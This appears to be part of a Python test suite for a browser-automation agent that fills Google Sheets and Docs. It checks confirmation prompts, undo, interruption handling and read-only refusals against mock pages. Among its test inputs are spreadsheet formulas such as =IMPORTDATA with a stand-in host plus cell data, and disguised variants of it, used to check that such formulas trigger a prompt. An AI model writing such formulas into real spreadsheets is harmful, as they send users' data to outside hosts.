    to = lambda r, c: R.js(f"S.at = [{r - 1}, {c}]; document.querySelector('#keys').dispatchEvent(new KeyboardEvent('keydown', {{key: 'ArrowDown', bubbles: true, cancelable: true}})); 1"); at = json.loads(R.js("JSON.stringify(S.at)"))
    R.js("S.raw.B28 = 'Original'; S.late = 65; 1"); to(9, 4); time.sleep(.7); g.lags.clear(); n = len(R.asked); out = R.step(do="gsheet", put="New", at="B28"); had = R.raw().get("B28"); R.undo()
    check("from an empty cell to a full one while the bar is late: undo brings back what stood there", had == "New" and R.raw().get("B28") == "Original", (out, had, R.raw().get("B28"), R.asked[n:]))
    to(4, 5); time.sleep(.5); R.js("document.querySelector('#fx').className += ' disabled-input'; 1"); no = refuses("is locked", lambda: R.step(do="gsheet", put="Mine", at="B28")); R.js("document.querySelector('#fx').classList.remove('disabled-input'); 1")
    check("the very first cell is locked: nothing typed, and he is back where he was", no and R.js("S.cell()") == "F4" and R.raw().get("B28") == "Original", (R.js("S.cell()"), R.raw().get("B28")))
    to(*at); R.js("S.late = 0; Object.keys(S.raw).filter(k => /^[A-C]2\\d$/.test(k)).forEach(k => delete S.raw[k]); 1"); check("and the sheet is as it was", R.raw() == full, (R.raw(), full))
    check("null leaves a cell as it is", R.step(do="gsheet", put=[["Groceries", None], [None, 80]], at="A3") == "Filled in A3:B4." and R.raw() == {**was, "A3": "Groceries", "B4": "80"}, R.raw()); R.undo()
    # what asks
    full = cells([[f"n{i}"] for i in range(12)], 10, 3); R.js(f"Object.assign(S.raw, {json.dumps(full)}); 1"); was = R.raw(); many = [[f"x{i}"] for i in range(12)]
    R.yes = False; check("12 filled cells: it asks, and no means nothing is typed", refuses("said no", lambda: R.step(do="gsheet", put=many, at="D10")) and "Replace 12 filled cells in D10:D21" in R.asked[0][0] and "n0, n1" in R.asked[0][1] and R.raw() == was, (R.asked, R.raw()))
    R.yes = lambda: R.js("S.raw.D12 = 'his'; 1"); check("it changed while the question was open: the yes does not count any more", refuses("changed while", lambda: R.step(do="gsheet", put=many, at="D10")) and "x0" not in R.raw().values(), R.raw()); R.js("S.raw.D12 = 'n2'; 1")
    R.yes = False; check("emptying a cell asks", refuses("said no", lambda: R.step(do="gsheet", put="", at="A2")) and "Empty 1 filled cell in A2" in R.asked[0][0] and R.raw() == was, R.asked)
    check("a formula that reaches out asks", refuses("said no", lambda: R.step(do="gsheet", put='=IMPORTDATA("https://x.example/?"&B2)', at="F1")) and "reach outside" in R.asked[0][0] and R.raw() == was, R.asked)
    check("also in the letters of another keyboard, and with a plus in front", all(refuses("said no", lambda: R.step(do="gsheet", put=x, at="F1")) and "reach outside" in R.asked[0][0] for x in ('\uff1dIMPORTDATA("x")', '+IMPORTXML(B2;1)', '=INDIRECT(A1)')) and R.raw() == was, R.asked)
    check("two reasons to ask are both in the question", refuses("said no", lambda: R.step(do="gsheet", put=[["", 'new'], ["=IMPORTDATA(A1)", 1]], at="A2")) and R.asked[0] == ("Put in a formula that can reach outside this file, and empty 1 filled cell in A2:B3, and replace 3 filled cells in A2:B3", "=IMPORTDATA(A1), Rent for the studio, 900, Food, $420.50") and R.raw() == was, R.asked)
    R.yes = True; R.step(do="gsheet", put=many, at="D10"); check("yes: all 12 are replaced", [R.raw()[f"D{10 + i}"] for i in range(12)] == [f"x{i}" for i in range(12)], R.raw()); out = R.undo(); check("and come back with undo", R.raw() == was, (out, R.raw())); R.yes = False
    # a question that is thought about reads the same sheet meanwhile
    back, w2 = [], R.at(); R.js("S.delay = 2500; 1"); ask = lambda: (undo.until(lambda: "both 1" in R.raw().values(), 20), g.kept.clear(), back.append(g.whole(w2))); t = threading.Thread(target=ask, daemon=True); t.start()
    R.step(do="gsheet", put=[[f"both {i}"] for i in range(9)], at="G2"); t.join(20); check("reading for a second request waits until the cells are in", back and [R.raw().get(f"G{2 + i}") for i in range(9)] == [f"both {i}" for i in range(9)] == [back[0].text(2 + i, 6) for i in range(9)] and len(R.tabs()) == 2, (R.raw(), back and back[0].paper()))
    R.js("S.delay = 300; for (let i = 2; i < 11; i++) delete S.raw['G' + i]; 1")
    # he says stop in the middle
    stop = lambda: undo.until(lambda: "Item 3" in R.raw().values(), 20) and setattr(R.L, "halted", True); threading.Thread(target=stop, daemon=True).start()
    try: R.step(do="gsheet", put=new, at="A30"); halted = False
    except Halt: halted = True
    part = len(R.raw()) - len(was); time.sleep(.5); check(f"stop in the middle: {part} of 48 cells are in and no more follow", halted and 3 < part < 48 and len(R.raw()) - len(was) == part and R.js("S.cell()") == "B4", (part, R.js("S.cell()")))
    out = R.undo(); check("and undo takes out those", R.raw() == was, (out, R.raw()))
    # and in the middle of a word, in a cell that has something in it
    R.L.halted = False; send, said = page.Page.chars, ""
    def cut_off(h, text, sure=False, stay=None, **kw):
        n = [0]; h.__dict__.update({"quit": lambda: n.__setitem__(0, n[0] + 1) or n[0] > 10} if "much longer" in text else {})
        try: send(h, text, sure, stay, **kw)
        finally: h.__dict__.pop("quit", None)
    page.Page.chars = cut_off
    try: R.step(do="gsheet", put="A much longer text than before", at="A2")
    except page.Stop as e: said = str(e)
    finally: page.Page.chars = send
    time.sleep(.5); check("stop in the middle of a word: the cell has in it what it had before, and he is back in his own", "said stop" in said and R.raw() == was and R.js("S.cell()") == "B4", (said, R.raw().get("A2"), R.js("S.cell()")))
    out = R.undo(); check("and there is nothing to take back", R.raw() == was, (out, R.raw()))
    # what cannot be
    check("a cell that is not in the sheet: nothing typed, no question left open", refuses("no cell A99", lambda: R.step(do="gsheet", put=5, at="A99")) and R.raw() == was and not R.js("!!document.querySelector('#ask')") and R.js("S.cell()") == "B4", R.js("S.cell()"))
    typed = R.js("S.keys"); R.tab(BASE + "/chat"); title = R.tabs(); mine = next(t for t in page.tabs(R.hwnd) if "Budget" in t["label"]); R.at().click(mine); time.sleep(.5); w = R.at()
    chat = next(t for t in page.tabs(R.hwnd) if t["label"].startswith("Chat")); send, count = page.Page.chars, [0]
    def home(): R.at().click(next(t for t in page.tabs(R.hwnd) if t["label"].startswith("Budget"))); time.sleep(.4)
    def slowly(h, text, sure=False, stay=lambda: None, **kw):         # he goes to the chat while the fifth cell is being typed
        count[0] += len(text) > 3 and text.endswith("word")
        if count[0] == 5 and len(text) > 3: count[0] += 1; send(h, text[:2], sure, stay, **kw); w.click(chat); undo.until(lambda: any(t["selected"] and t["label"].startswith("Chat") for t in page.tabs(R.hwnd)), 2); return send(h, text[2:], sure, stay, **kw)
        send(h, text, sure, stay, **kw)
    def off_he_goes(at):
        count[0], page.Page.chars = 0, slowly
        try: return refuses("another tab", lambda: R.step(do="gsheet", put=[[f"{i}word"] for i in range(9)], at=at))
        finally: page.Page.chars = send
    ok = off_he_goes("G2"); home(); R.js("document.getElementById('t-name-box').focus(); 1"); half = R.raw().get("G6"); R.js("document.getElementById('keys').focus(); 1"); out = R.undo()
    check("he goes to another tab in the middle of a word, and half of it stays in the cell: undo knows that as its own", ok and half and "4word".startswith(half) and R.raw() == was, (half, out, R.raw()))
    def first(h, text, sure=False, stay=None, **kw):
        if text == "irst line":
            send(h, text[:4], sure, stay, **kw)
            w.click(chat)
            undo.until(lambda: any(t["selected"] and t["label"].startswith("Chat") for t in page.tabs(R.hwnd)), 2)
            text = text[4:]
        send(h, text, sure, stay, **kw)
    with patch.object(page.Page, "chars", first):
        ok = refuses("another tab", lambda: R.step(do="gsheet", put="First line\nSecond line", at="A2"))
    home(); R.js("document.getElementById('t-name-box').focus(); 1"); half = R.raw().get("A2"); R.js("document.getElementById('keys').focus(); 1"); out = R.undo()
    check("he leaves before the first line break: undo restores the original cell", ok and half == "First" and out[0] and R.raw() == was and R.js("S.keys", "Chat") == 0, (half, out, R.raw()))
    try: check("he goes to another tab in the middle: it ends there, and not one key goes to that page", off_he_goes("G2") and R.js("S.keys", "Chat") == 0, R.js("S.keys", "Chat"))
    finally: page.Page.chars = send
    check("undo from there does nothing to that page either", "not showing" in R.undo()[1] and R.js("S.keys", "Chat") == 0)
    page.Page(R.h, R.p.pid, R.hwnd).close_tab(); time.sleep(.4); home()
    for file, says in (("view", "only there to be read"), ("locked", ""), ("deaf", "do not show what was put in")):
        R.go(f"/spreadsheets/d/{file}/edit?gid=1#gid=1"); was = R.raw(); check(f"{file}: it is not called done", refuses(says, lambda: R.step(do="gsheet", put=[["a word", 5]], at="A7")) and "a word" not in str({k: v for k, v in R.raw().items() if k != "A7"}) and "5" not in R.raw().values(), R.raw())
    jumps(R)
    R.go("/spreadsheets/d/odd/edit?gid=5#gid=5"); check("a place inside a merged cell is no cell", refuses("no cell B1", lambda: R.step(do="gsheet", put=5, at="B1")))


# At the first letter for one box, the cursor goes to another one, as when he clicks there. That one counts every key it gets
JUMP = """(from, to) => { const other = document.querySelector(`[aria-label=${to}]`); window.other = other; window.got = [];
  for (const kind of ['keydown', 'input']) other.addEventListener(kind, e => got.push(e.key || e.data || kind), true);
  document.getElementById(from).addEventListener('input', () => { other.focus(); other.select() }, {once: true}); return 1 }"""


def jumps(R):
    """The cursor goes to another box of the same page while a cell, or its name, is typed. Not one letter goes there."""
    for what, at in (("a cell", "keys"), ("the name of a cell", "t-name-box")):
        R.go("/spreadsheets/d/locked/edit?gid=1#gid=1"); R.go("/spreadsheets/d/budget/edit?gid=1#gid=1"); was = R.raw(); R.js(f"({JUMP})('{at}', 'Zoom')")
        no = refuses("went somewhere else meanwhile, so it ends there" + ". A part of it can be in B7 now" * (at == "keys"), lambda: R.step(do="gsheet", put="ABCDEF", at="B7")); time.sleep(.3)
        check(f"he clicks into another box while {what} is typed: nothing is typed there, and he is told what can be left behind", no and R.js("other.value") == "100%" and R.js("got.length") == 0 and R.raw() == was, (R.js("JSON.stringify([other.value, got])"), R.raw()))
    R.go("/spreadsheets/d/budget/edit?gid=1#gid=1"); was = R.raw()
    for text, n in (("ABCDEFGH", 2), ("ABCDEFGH", 7), ("ABCDEFGH", 8)):             # he clicks on another cell after so many letters: that one has something in it, and all cells share one box
        R.js(f"window.n=0;window.off?.();{{const k=document.querySelector('#keys'),f=()=>++n==={n}&&document.querySelector('canvas').onmousedown({{preventDefault(){{}},offsetX:40,offsetY:30}});k.addEventListener('input',f);window.off=()=>k.removeEventListener('input',f)}}1")
        no = refuses("went somewhere else meanwhile, so it ends there. A part of it can be in B7 now", lambda: R.step(do="gsheet", put=text, at="B7")); time.sleep(.3); at = R.js("S.cell()"); left = R.js("document.querySelector('#keys').value"); R.js("window.off();1"); now = R.raw(); had = now.pop("B7", None)
        check(f"he clicks on another cell after {n} letters: that one keeps what it has, he stays there, and he is told", no and now == {k: v for k, v in was.items() if k != "B7"} and at == "A2" and not left and text.startswith(had or ""), (no, at, left, had, now.get("A2"))); R.go("/spreadsheets/d/locked/edit?gid=1#gid=1"); R.go("/spreadsheets/d/budget/edit?gid=1#gid=1"); R.js("S.raw['B7']='';1")
    for his in ("2", "BC", "x"):                 # all of it had arrived, and then he began to write in that other cell: that is his, also when the same letters are in the text
        R.js(f"window.n=0;window.off?.();{{const k=document.querySelector('#keys'),f=()=>++n===8&&(document.querySelector('canvas').onmousedown({{preventDefault(){{}},offsetX:40,offsetY:30}}),setTimeout(()=>{{k.value='{his}';k.dispatchEvent(new Event('input'))}},250));k.addEventListener('input',f);window.off=()=>k.removeEventListener('input',f)}}1")
        no = refuses("", lambda: R.step(do="gsheet", put="1BCDEF12", at="B7")); time.sleep(.4); at, left = R.js("S.cell()"), R.js("document.querySelector('#keys').value"); R.js("window.off();1")
        check(f"he clicks on another cell and writes {his!r} there: that stays", no and at == "A2" and left == his, (no, at, left)); R.go("/spreadsheets/d/locked/edit?gid=1#gid=1"); R.go("/spreadsheets/d/budget/edit?gid=1#gid=1"); R.js("S.raw['B7']='';1")
    R.go("/spreadsheets/d/locked/edit?gid=1#gid=1"); was = R.raw(); at = R.js("S.locked"); no = refuses("", lambda: R.step(do="gsheet", put="ABCDEF", at=at)); time.sleep(.3)
    check("a protected cell opens a box of its own: nothing is typed into that one", no and not R.js("document.querySelector('#ask input')?.value || ''") and R.raw() == was, (at, R.js("document.querySelector('#ask input')?.value"), R.raw()))


def documents(R):
    lines = lambda: json.loads(R.js("JSON.stringify(S.lines)")); R.go("/document/d/notes/edit?tab=t.0")
    said, ms = timed(lambda: R.step(do="gdoc", add="Next steps\nAda's team calls the bank.", at="end")); check(f"two paragraphs at the end, there once, seen in the saved copy ({ms} ms)", lines() == LINES + ["Next steps", "Ada\u2019s team calls the bank."] and said == "Wrote it at the end of the document.", (said, lines()[-4:]))
    out, ms = timed(R.undo); check(f"undo takes them out letter for letter ({ms} ms)", out[0] and lines() == LINES, (out, lines()[-3:]))
    R.step(do="gdoc", add="Draft of today", at="start"); check("a paragraph at the start", lines() == ["Draft of today"] + LINES, lines()[:3])
    R.js("S.lines.push('his own line'); S.at = [0, 0]; 1"); R.js("document.querySelector('#keys').dispatchEvent(new Event('input')); 1"); time.sleep(1.6); out = R.undo(); check("he wrote something since: undo leaves the document alone", "changed since" in out[1] and lines() == ["Draft of today"] + LINES + ["his own line"], (out, lines()[-2:]))
    first = R.step(do="gdoc", read=1); check("read in parts", first.startswith("Draft of today\nMeeting notes") and "(part 1 of 2)" in first and "Zanzibar" in R.step(do="gdoc", read=2), first[-200:])
    R.go("/document/d/read/edit"); check("one that is only there to be read", refuses("only there to be read", lambda: R.step(do="gdoc", add="x y")) and not R.js("S.keys"))
    r = R.say("How many words are in this document?"); check("the saved words, without the title, and no model", r["status"] == "done" and f"{len(' '.join(LINES).split())} words" in r["say"] and not R.brain.asked and not R.js("S.keys"), r)
    check("not just some of the words", not R.g.quick("Count the words in this document except the first page", R.at()))
    DOCS["example"] = dict(title="One", lines=["One-word title", "Ada’s fee is 1,200.50 — due Monday."])
    R.go("/document/d/example/edit"); check("a hyphen, an apostrophe and a number, but no word for the dash", "8 words" in R.step(do="gdoc", count="words"))
    r = R.say("Where does it mention the fee?", '{"do":"gdoc","find":"fee"}\n{"do":"look"}', '{"do":"done","say":"In the second line."}')
    check("a search gives the planner the line with the fee, without typing", len(R.brain.asked) == 2 and '"do":"gdoc","find"' in R.brain.asked[0] and "1,200.50" in R.brain.asked[1] and not R.js("S.keys"), r)
    DOCS["example"]["lines"] = [""]
    check("count from a fresh copy, also when it is empty", "0 words" in R.step(do="gdoc", count="words"))
    R.go("/document/d/mute/edit"); (ok, ms) = timed(lambda: refuses("does not have it yet", lambda: R.step(do="gdoc", add="Nobody took this"))); check(f"typing that does not arrive is not called done ({ms} ms)", ok and lines() == LINES)
    R.go("/document/d/away/edit"); R.step(do="gdoc", add="Second line."); check("the cursor was nowhere: it is put into the text first", lines() == ["One line.", "Second line."], lines())
    R.go("/document/d/blank/edit"); R.step(do="gdoc", add="Hello there."); check("an empty document gets no empty line first", lines() == ["Hello there."], lines()); R.undo(); check("and is empty again after undo", lines() == [""], lines())
    R.go("/document/d/away/edit"); was = lines(); R.js(f"({JUMP})('keys', 'Rename')"); no = refuses("", lambda: R.step(do="gdoc", add="Zebra crossing", at="end")); time.sleep(.3); now = lines()
    check("he clicks into the title while a document is written: nothing is typed there", no and R.js("other.value") == "Away" and R.js("got.length") == 0 and now[:len(was)] == was and len("".join(now)) <= len("".join(was)) + 1, (R.js("JSON.stringify([other.value, got])"), now))


def planner(R):
    """The whole way: his words, the planner, the window."""
    J = json.dumps; done = '{"do":"done","say":"It is in."}'; R.go("/spreadsheets/d/budget/edit?gid=1#gid=1"); was = R.raw()
    r = R.say("add the insurance for 120 to my budget", '{"do":"gsheet","read":"all"}\n{"do":"look"}', J(dict(do="gsheet", put=[["Insurance", 120]], at="A25")) + "\n" + done)
    check(f"read, then written, then said ({r['total_ms']} ms)", r["status"] == "done" and r["say"] == "It is in." and R.raw() == {**was, "A25": "Insurance", "B25": "120"} and '"do":"gsheet"' in R.brain.asked[0] and "2 | Rent for the studio | 900" in R.brain.asked[1], (r, R.raw(), R.brain.asked[1][:900] if R.brain.asked[1:] else ""))
    r = R.say("undo that"); check("undo that", r["status"] == "done" and R.raw() == was, (r["say"], R.raw()))
    r = R.say("Put 45 in C7"); check(f'"put 45 in C7" needs no model ({r["total_ms"]} ms)', r["status"] == "done" and not R.brain.asked and R.raw() == {**was, "C7": "45"} and r["say"] == "Filled in C7.", (r, R.raw())); R.say("undo that")
    # from a page into the sheet, two tabs of one window
    R.tab(BASE + "/orders"); R.at().click(next(t for t in page.tabs(R.hwnd) if t["label"].startswith("Budget"))); time.sleep(.5); w = R.at(); other = next(t for t in w.tabs if t["label"].startswith("Orders")); w.click(other); time.sleep(.5); w = R.at(); mine = next(t for t in w.tabs if t["label"].startswith("Budget"))
    names = lambda prompt: [l.split()[1] for l in prompt.split("\n") if l.startswith("Table")]
    r = R.say("Copy the orders from this page into the budget sheet", J(dict(do="tab", id=mine["id"])) + '\n{"do":"look"}', lambda p: J({"do": "fill", "from": names(R.brain.asked[0])[0], "to": names(p)[-1], "cols": {"Order": "Item", "Total": "Amount"}}) + "\n" + done)
    check(f"24 orders of a page go below the last row of the sheet, exactly ({r['total_ms']} ms)", r["status"] == "done" and R.raw() == {**was, **cells(ORDERS, max(int("".join(filter(str.isdigit, k))) for k in was if k[0] in "AB") + 1)}, (r["say"], R.raw()))
    r = R.say("undo that"); check("and undo takes them out", R.raw() == was, (r["say"], R.raw()))


def gone(R):
    """Last of all: the browser is closed while cells are being filled."""
    R.go("/spreadsheets/d/budget/edit?gid=1#gid=1"); was = sum(1 for k in SHEETS["budget"][1]["raw"].values() if k)
    threading.Thread(target=lambda: undo.until(lambda: sum(1 for k in SHEETS["budget"][1]["raw"].values() if k) > was + 2, 20) and R.p.kill(), daemon=True).start()
    try: said, ms = timed(lambda: R.say("add twenty rows", json.dumps(dict(do="gsheet", put=[[f"row {i}"] for i in range(20)], at="H20")) + '\n{"do":"done","say":"It is in."}', '{"do":"fail","say":"The browser was closed."}', '{"do":"fail","say":"The browser was closed."}'))
    except Exception as e: said, ms = dict(status=repr(e)), 0
    check(f"the browser is closed in the middle: it does not say that it is done ({ms} ms)", said["status"] in ("fail", "failed", "error", "stopped") and "It is in" not in str(said.get("say")), said)


def live(R):
    g, hwnd = R.g, R.hwnd
    def go(url): page.Page(R.h, R.p.pid, hwnd).visit(url); time.sleep(6); return R.at()
    w = R.at(); times = []
    for _ in range(3): g.kept.clear(); t, ms = timed(lambda: g.whole(w)); times.append(ms)
    rows = t.paper(); print("   ", rows[:3], len(rows), times)
    check(f"Class Data: 31 rows, six columns, nothing empty ({sorted(times)[1]} ms, the middle of 3)", len(rows) == 32 and all(t.text(r, c) for r in range(1, 32) for c in range(6)) and t.text(1, 0) == "Student Name", rows[:3])
    want = [(r, c) for r in (1, 2, 17, 31) for c in (0, 3, 5)]; now, ms = timed(lambda: g.walk(R.at(), want)); check(f"12 cells asked for one by one say the same ({ms} ms)", all(across.flat(now[x]) == t.text(*x) for x in want), now)
    check("his tab is back", len(R.tabs()) == 1 and not w.url.endswith("htmlview"), R.tabs()); check("it is only there to be read, and says so", refuses("only there to be read", lambda: g.write(R.at(), {(40, 1): "x"}, {(40, 1): ""}, {})))
    print("   ", g.seen(R.at())[:500]); w = go("https://docs.google.com/document/d/1wMug3am8p-gJoTW0bOiMSHR88TCyC9v3cGprcIuUIYY/edit"); got, ms = timed(lambda: R.host.reader.read(w))
    print("   ", len(got.text), got.gaps, got.thin, w.blind, got.text[:80], "...", got.text[-90:]); check(f"a real document: all of its text ({ms} ms)", len(got.text) > 5000 and not got.gaps, got.text[:300])
    check("writing into it is refused before a key is pressed", refuses("only there to be read", lambda: g.gdoc_add(R.at(), dict(do="gdoc", add="never typed"))))


def main():
    global BASE
    if WHAT in ("", "words"): plain_words()
    if WHAT != "words":
        if WHAT == "live": R = Room("https://docs.google.com/spreadsheets/d/1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms/edit?gid=0#gid=0"); time.sleep(7)
        else:
            class Server(http.server.ThreadingHTTPServer): daemon_threads = True
            S = Server(("127.0.0.1", 0), Pages); threading.Thread(target=S.serve_forever, daemon=True).start(); BASE = gdocs.HOST = f"http://127.0.0.1:{S.server_port}"
            R = Room(BASE + "/spreadsheets/d/budget/edit?gid=1#gid=1"); R.tab(BASE + "/orders"); R.at().click(page.tabs(R.hwnd)[0]); time.sleep(.6)
        try:
            if WHAT == "live": live(R)
            else:
                for part in (reading, writing, documents, planner, gone):
                    if WHAT in ("", part.__name__): print(f"--- {part.__name__}"); R.L.halted = False; part(R)
        except Exception: import traceback; traceback.print_exc(); good.append(False); print('    the page:', R.lc.pages()[0]['url'], R.js("JSON.stringify([S.keys, S.at, (S.lines || []).slice(-3), document.activeElement.id])"))
        finally: R.close()
    print(f"{sum(good)} of {len(good)}"); sys.stdout.flush(); os._exit(sum(good) < len(good))


if __name__ == "__main__": main()          # count_test.py and rest_test.py use the pages
